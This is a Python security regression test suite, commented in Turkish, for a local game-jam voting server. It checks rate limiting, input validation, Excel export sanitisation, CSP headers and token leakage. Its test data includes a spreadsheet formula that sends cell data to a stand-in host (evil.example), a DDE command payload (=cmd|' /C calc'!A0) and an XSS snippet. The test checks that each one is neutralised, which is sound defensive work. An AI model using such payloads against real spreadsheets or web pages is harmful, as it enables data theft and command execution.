# -*- coding: utf-8 -*-
"""Seyirci tarafı saldırgan incelemesi — regresyon testleri (yalnız 127.0.0.1, geçici LOCALAPPDATA).

A) erişim kapısı kaba kuvveti (PIN / kod / isim): voterId döndürerek sınırsız deneme yok
B) gövde/alan doğrulaması: derin iç içe JSON, Infinity/NaN puan, voterId biçimi
C) Excel dışa aktarımı: formül enjeksiyonu (=HYPERLINK…) düz metin kalır
D) access.json atomik yazım + bozuk dosya kenara alınır (kodlar sessizce değişmez)
E) sunucunun verdiği HTML sayfaları: sıkı CSP + güvenlik başlıkları (oy, kod panosu, geçersiz,
   kök, sayaç/OBS), satır içi olay/stil özniteliği yok, CORS yok
F) sızıntı: kapalıyken /api/current, /api/codes ve sayaç uçları puan/sıra/oy sayısı vermez
Çalıştır: python tests/audience_security_test.py
"""
import os
import re
import sys
import json
import time
import base64
import hashlib
import socket
import tempfile
import http.client

TMP = tempfile.mkdtemp(prefix="jd_aud_sec_")
os.environ["LOCALAPPDATA"] = TMP
ROOT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..")
sys.path.insert(0, os.path.join(ROOT, "backend"))
import voting_server as VS          # noqa: E402
import countdown_page as CD         # noqa: E402
import voter_page as VP             # noqa: E402

try:
    sys.stdout.reconfigure(encoding="utf-8")
except Exception:
    pass

R = []


def chk(name, ok, extra=""):
    R.append(bool(ok))
    print(("PASS  " if ok else "FAIL  ") + name + ((" — " + str(extra)[:220]) if (extra != "" and not ok) else ""))


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


CFG = {"scale": 10, "categories": [{"id": "overall", "label": "G", "weight": 100, "enabled": True}],
       "rateLimit": {"enabled": False},
       "groups": {"jury": {"enabled": True, "weight": 40, "label": "J", "access": "pin", "pin": "4821"},
                  "team": {"enabled": True, "weight": 20, "label": "T", "access": "codes", "codeCount": 3},
                  "names": {"enabled": True, "weight": 10, "label": "N", "access": "names",
                            "names": ["Ayşe Yılmaz", "Mehmet Kaya"]},
                  "audience": {"enabled": True, "weight": 30, "label": "A", "access": "open", "limit": 0}}}
srv = VS.VotingServer()
info = srv.start(free_port(), CFG, {"jamName": "X", "language": "tr"})
PORT, T, B = info["port"], info["group_tokens"], info["board_tokens"]
srv.set_current({"id": "g1", "name": "Game 1"})


def req(method, path, body=None, raw=None, headers=None, port=None):
    c = http.client.HTTPConnection("127.0.0.1", port or PORT, timeout=10)
    h = {"Content-Type": "application/json"}
    h.update(headers or {})
    data = raw if raw is not None else (json.dumps(body).encode() if body is not None else None)
    try:
        c.request(method, path, body=data, headers=h)
        r = c.getresponse()
        out = r.read()
        try:
            j = json.loads(out)
        except Exception:
            j = None
        return r.status, j, {k.lower(): v for k, v in r.getheaders()}, out
    except Exception as e:                      # bağlantı yanıtsız koptu (işleyici çöktü)
        return "EXC:" + type(e).__name__, None, {}, b""
    finally:
        c.close()


def access(group, voter, ip, **kw):
    body = dict({"t": T[group], "voter": voter}, **kw)
    st, j, _, _ = req("POST", "/api/access", body, headers={"X-Forwarded-For": ip})
    return st, j


try:
    # ------------------------------------------------------------ A) kaba kuvvet
    n = VS.ACCESS_FAIL_MAX
    res = [access("jury", "atk%d" % i, "203.0.113.9", pin="%04d" % (1000 + i)) for i in range(n)]
    chk("ilk %d yanlış PIN normal 'bad_pin' (kullanılabilirlik)" % n, all(st == 200 and j["error"] == "bad_pin" for st, j in res), res[-1])
    st, j = access("jury", "atk-next", "203.0.113.9", pin="0000")
    chk("eşik sonrası voterId döndürmek işe yaramaz → 429 rate + bekleme", st == 429 and j["error"] == "rate" and j["wait"] > 0, (st, j))
    st, j = access("jury", "atk-right", "203.0.113.9", pin="4821")
    chk("men süresinde DOĞRU PIN de reddedilir (saldırgan bedava deneyemez)", st == 429, (st, j))
    st, j = req(
        "POST", "/api/access", {"t": T["jury"], "voter": "atk-xff", "pin": "4821"},
        headers={"X-Forwarded-For": "198.51.100.77, 203.0.113.9"})[:2]
    chk("sahte XFF (solda) men'i atlatamaz: en sağdaki IP sayılır", st == 429, (st, j))
    st, j = access("jury", "legit-1", "198.51.100.20", pin="4821")
    chk("başka IP'deki jüri etkilenmez", st == 200 and j["ok"], (st, j))
    ok = [access("jury", "legit-ok%d" % i, "198.51.100.21", pin="4821")[0] for i in range(n + 5)]
    chk("başarılı girişler sayılmaz (aynı NAT'tan %d doğru giriş)" % (n + 5), all(s == 200 for s in ok), ok[-3:])
    # kod ve isim kapısı da aynı sayaçta
    for i in range(n):
        access("team", "c%d" % i, "203.0.113.10", code="ZZZ%d" % (i % 10))
    st, j = access("team", "c-next", "203.0.113.10", code=srv.access["codes"]["team"][0]["code"])
    chk("kod kaba kuvveti de sınırlı (doğru kod men süresinde 429)", st == 429, (st, j))
    for i in range(n):
        access("names", "n%d" % i, "203.0.113.11", name="Rastgele %d" % i)
    st, j = access("names", "n-next", "203.0.113.11", name="Ayşe Yılmaz")
    chk("isim tahmini de sınırlı", st == 429, (st, j))
    # pencere dolunca kendiliğinden açılır
    srv._acc_fail["203.0.113.9"] = [time.time() - VS.ACCESS_FAIL_WINDOW - 1] * n
    st, j = access("jury", "after-window", "203.0.113.9", pin="4821")
    chk("pencere dolunca IP yeniden dener", st == 200 and j["ok"], (st, j))
    # tablo sınırı: binlerce IP ile kendi sayacını sıfırlatamaz
    srv._acc_fail.clear()
    for i in range(n):
        srv._access_failed("attacker")
    for i in range(5100):
        srv._access_failed("2001:db8::%x" % i)
    chk("sayaç tablosu binlerce IP ile sıfırlatılamaz", srv._access_wait("attacker") > 0)
    srv._acc_fail.clear()

    # ------------------------------------------------------------ B) gövde / alan doğrulaması
    deep = b'{"t":"x","a":' + b"[" * 7000 + b"]" * 7000 + b"}"
    st, j, _, _ = req("POST", "/api/vote", raw=deep)
    chk("derin iç içe JSON → 400 (işleyici çökmez)", st == 400, st)
    for bad in ("Infinity", "-Infinity", "NaN", "1e999"):
        raw = ('{"t":"%s","voter":"v_inf","game_id":"g1","scores":{"overall":%s}}' % (T["audience"], bad)).encode()
        st, j, _, _ = req("POST", "/api/vote", raw=raw)
        chk("puan %s → 400 invalid score" % bad, st == 400 and j and j.get("error") == "invalid score", (st, j))
    for v in ('=HYPERLINK("http://evil.example/?"&A1,"x")', "<img src=x onerror=alert(1)>", "a b", "x" * 129, "@SUM(1)"):
        st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": v, "game_id": "g1", "scores": {"overall": 5}})
        chk("voterId %r → 400" % v[:18], st == 400, (st, j))
    st, j, _, _ = req("POST", "/api/access", {"t": T["jury"], "voter": "=1+1", "pin": "4821"})
    chk("erişimde biçimsiz voterId → 400", st == 400, st)
    st, j, _, _ = req("GET", "/api/current?t=%s&voter=%s" % (T["audience"], "%3Cscript%3E"))
    chk("/api/current biçimsiz voterId → 400 (aktif sayaca yazılmaz)", st == 400 and "<script>" not in srv._seen, st)
    st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": "v_0a1b2c3d4e5f60718293a4b5", "game_id": "g1", "scores": {"overall": 5}})
    chk("telefonun ürettiği biçim (v_ + onaltılık) kabul", st == 200 and j["ok"], (st, j))
    st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": "v_legacy9", "game_id": "nope", "scores": {"overall": 5}})
    chk("bilinmeyen oyun → 409", st == 409, st)
    st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": "v_legacy9", "game_id": "g1", "scores": {"overall": 11}})
    chk("ölçek dışı puan → 400", st == 400, st)
    st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": "v_legacy9", "game_id": "g1", "scores": {"hacked": 10}})
    chk("bilinmeyen ölçüt → 400 (yok sayılır, boş kalır)", st == 400, st)

    # ------------------------------------------------------------ C) Excel formül enjeksiyonu
    from openpyxl import load_workbook
    with srv._lock:
        srv.votes.append({"group": "audience", "game_id": "g1", "game_name": "=1+1",
                          "scores": {"overall": 7}, "voter": '=HYPERLINK("http://evil.example/?"&A1,"x")', "ts": time.time()})
        srv._rebuild_index()
    path = os.path.join(TMP, "out.xlsx")
    srv.export_xlsx(path, game_meta={"g1": {"team": "=cmd|' /C calc'!A0", "url": "@SUM(1)"}})
    wb = load_workbook(path)
    cells = [c for ws in wb for row in ws.iter_rows() for c in row]
    formulas = [(c.parent.title, c.coordinate, c.value) for c in cells if c.data_type == "f"]
    chk("dışa aktarımda formül hücresi YOK", not formulas, formulas[:3])
    chk("tehlikeli değerler düz metin olarak korunur", any(c.value == '=HYPERLINK("http://evil.example/?"&A1,"x")' for c in cells)
        and any(c.value == "=cmd|' /C calc'!A0" for c in cells))

    # ------------------------------------------------------------ D) access.json atomik
    before = open(VS.ACCESS_FILE, encoding="utf-8").read()
    real_dump = json.dump

    def boom(obj, f, **kw):
        f.write('{"codes": {"te')          # yarım yazım → çökme
        raise OSError("disk dolu / süreç öldürüldü")
    VS.json.dump = boom
    try:
        srv._save_access()
    finally:
        VS.json.dump = real_dump
    chk("yazım ortasında hata: access.json eski hâliyle sağlam", open(VS.ACCESS_FILE, encoding="utf-8").read() == before)
    left = [f for f in os.listdir(os.path.dirname(VS.ACCESS_FILE)) if f.startswith("access.json.") and f.endswith(".tmp")]
    chk("yarım .tmp dosyası kalmaz", not left, left)
    codes = [c["code"] for c in srv.access["codes"]["team"]]
    s2 = VS.VotingServer()
    s2.config = CFG
    s2._load_access()
    chk("yeniden açılışta dağıtılmış kodlar aynı", [c["code"] for c in s2.access["codes"]["team"]] == codes)
    open(VS.ACCESS_FILE, "w", encoding="utf-8").write(before[: len(before) // 2])
    s3 = VS.VotingServer()
    s3.config = CFG
    s3._load_access()
    aside = [f for f in os.listdir(os.path.dirname(VS.ACCESS_FILE)) if f.startswith("access.json.corrupt-")]
    chk("bozuk access.json sessizce ezilmez: .corrupt-* olarak kenara alınır", len(aside) == 1, aside)
    open(VS.ACCESS_FILE, "w", encoding="utf-8").write(before)

    # ------------------------------------------------------------ E) HTML sayfaları: CSP + başlıklar
    def inline_hashes(page):
        return {"'sha256-%s'" % base64.b64encode(hashlib.sha256(m.encode()).digest()).decode()
                for m in re.findall(r"<script(?![^>]*\ssrc=)[^>]*>(.*?)</script>", page, re.S)}
    pages = {"oy": "/v/" + T["audience"], "kapı": "/v/" + T["jury"], "kod panosu": "/k/" + B["team"],
             "geçersiz": "/v/yok-boyle", "kök": "/"}
    for name, p in pages.items():
        st, _, hd, body = req("GET", p, headers={"Accept-Encoding": "gzip"} if name == "oy" else None)
        if hd.get("content-encoding") == "gzip":
            import gzip
            body = gzip.decompress(body)
        page = body.decode("utf-8")
        csp = hd.get("content-security-policy", "")
        script_src = re.search(r"script-src ([^;]*)", csp)
        script_src = script_src.group(1) if script_src else ""
        want = inline_hashes(page)
        chk("%s: CSP default-src 'none' + frame-ancestors 'none' + eval yok" % name,
            "default-src 'none'" in csp and "frame-ancestors 'none'" in csp and "unsafe-eval" not in csp
            and "base-uri 'none'" in csp and "form-action 'none'" in csp, csp[:160])
        chk("%s: script-src yalnız bu sayfanın blokları (özet)" % name,
            (set(re.findall(r"'sha256-[^']+'", script_src)) == want) if want else script_src.strip() == "'none'",
            script_src[:120])
        chk("%s: nosniff + no-referrer + X-Frame-Options DENY + CORS yok" % name,
            hd.get("x-content-type-options") == "nosniff" and hd.get("referrer-policy") == "no-referrer"
            and hd.get("x-frame-options") == "DENY" and "access-control-allow-origin" not in hd, hd)
        chk("%s: satır içi olay/stil özniteliği yok" % name,
            not re.search(r"<[a-z][^>]*\son[a-z]+\s*=", page, re.I) and not re.search(r"<[a-z][^>]*\sstyle\s*=", page, re.I))
        chk("%s: dış kaynak yüklenmez" % name, not re.search(r'(src|href)="(https?:)?//', page))
    chk("telefon cihaz kimliği crypto.getRandomValues ile (Math.random değil)",
        "crypto.getRandomValues" in VP.VOTER_PAGE and "voterId='v_'+Math.random()" not in VP.VOTER_PAGE)
    # sayaç / OBS sunucusu
    httpd, cport = CD.start_countdown_server(lambda: {"countdown": {}, "jam": {"name": "X"}, "theme": {}, "effect": {}, "cdtext": {}},
                                             port=free_port())
    try:
        st, _, hd, body = req("GET", "/", port=cport)
        csp = hd.get("content-security-policy", "")
        page = body.decode("utf-8")
        chk("sayaç: CSP (betik özetli, eval/dış kaynak yok)", "default-src 'none'" in csp
            and set(re.findall(r"'sha256-[^']+'", csp)) == inline_hashes(page) and "unsafe-eval" not in csp
            and "http" not in csp, csp[:160])
        chk("sayaç: frame-ancestors yok (yayın araçları gömebilir) + nosniff",
            "frame-ancestors" not in csp and hd.get("x-content-type-options") == "nosniff")
        chk("sayaç: sunucu sürümü sızmaz", (hd.get("server") or "").strip() == "JamDeck", hd.get("server"))
        st, j, hd, _ = req("GET", "/config.json", port=cport)
        chk("sayaç /config.json: CORS yok (başka site okuyamaz)", st == 200 and "access-control-allow-origin" not in hd, hd)
    finally:
        httpd.shutdown()
        httpd.server_close()

    # ------------------------------------------------------------ G) kod panosu AYRI token
    chk("token'lar ≥128 bit (seçmen, pano, sonuç)", all(len(t) >= 22 for t in list(T.values()) + list(B.values()) + [info["admin_token"]]))
    chk("pano token'ları seçmen token'larından farklı", not set(B.values()) & set(T.values()))
    for g in ("team", "jury"):
        st, _, _, _ = req("GET", "/k/" + T[g])
        chk("eski pano bağlantısı /k/<seçmen token'ı> → 404 (%s)" % g, st == 404, st)
        st, j, _, _ = req("GET", "/api/codes?t=" + T[g])
        chk("/api/codes seçmen token'ıyla → 404, kod yok (%s)" % g, st == 404 and "codes" not in (j or {}), (st, j))
    st, j, _, _ = req("GET", "/api/codes")
    chk("/api/codes token'sız → 404", st == 404, st)
    st, j, _, _ = req("GET", "/api/codes?t=" + B["team"])
    chk("/api/codes pano token'ıyla → kodlar", st == 200 and len(j["codes"]) == 3, (st, j))
    st, _, _, body = req("GET", "/k/" + B["team"])
    kp = body.decode("utf-8")
    chk("pano sayfası 200 + oy düğmesi seçmen bağlantısına", st == 200 and "/v/" + T["team"] in kp, st)
    # pano token'ı seçmen tarafında HİÇBİR yerde görünmez
    seen = []
    for g in T:
        for p in ("/v/" + T[g], "/api/current?t=%s&voter=v_scan1" % T[g]):
            st, _, hd, body = req("GET", p)
            seen.append(body.decode("utf-8", "replace") + json.dumps(hd))
        st, j, hd, body = req("POST", "/api/access", {"t": T[g], "voter": "v_scan1", "code": "XXXX", "pin": "0", "name": "x"},
                              headers={"X-Forwarded-For": "192.0.2.200"})
        seen.append(body.decode("utf-8", "replace") + json.dumps(hd))
    st, _, hd, body = req("GET", "/v/bilinmeyen")
    seen.append(body.decode("utf-8", "replace") + json.dumps(hd))
    blob = "".join(seen)
    chk("pano token'ı seçmen sayfalarında/yanıtlarında yok", not any(b in blob for b in B.values()))

    # ------------------------------------------------------------ F) sızıntı
    srv.set_closed(True)
    st, j, hd, _ = req("GET", "/api/current?t=%s&voter=v_leak1" % T["audience"])
    blob = json.dumps(j)
    chk("kapalıyken /api/current: puan/sıra/oy sayısı yok", st == 200 and j["closed"] is True
        and not re.search(r'"(score|scores|weighted|rank|votes|count|avg|average|results)"', blob), blob[:200])
    st, j, hd, _ = req("GET", "/api/codes?t=%s" % B["team"])
    chk("/api/codes: yalnız kod + kullanıldı bayrağı (cihaz kimliği yok)",
        st == 200 and all(set(c) == {"code", "claimed"} for c in j["codes"]), j)
    for t in ("", "x" * 11, T["jury"]):
        st, j, _, _ = req("GET", "/api/results?t=" + t)
        chk("/api/results yanlış/seçmen token → 403 (%r)" % t[:6], st == 403, st)
    st, j, _, _ = req("POST", "/api/vote", {"t": T["audience"], "voter": "v_closed1", "game_id": "g1", "scores": {"overall": 5}})
    chk("kapalı oylamada oy → 409", st == 409, st)
    srv.set_closed(False)
finally:
    srv.stop()

ok = sum(R)
print("\n%d/%d passed" % (ok, len(R)))
sys.exit(0 if ok == len(R) else 1)
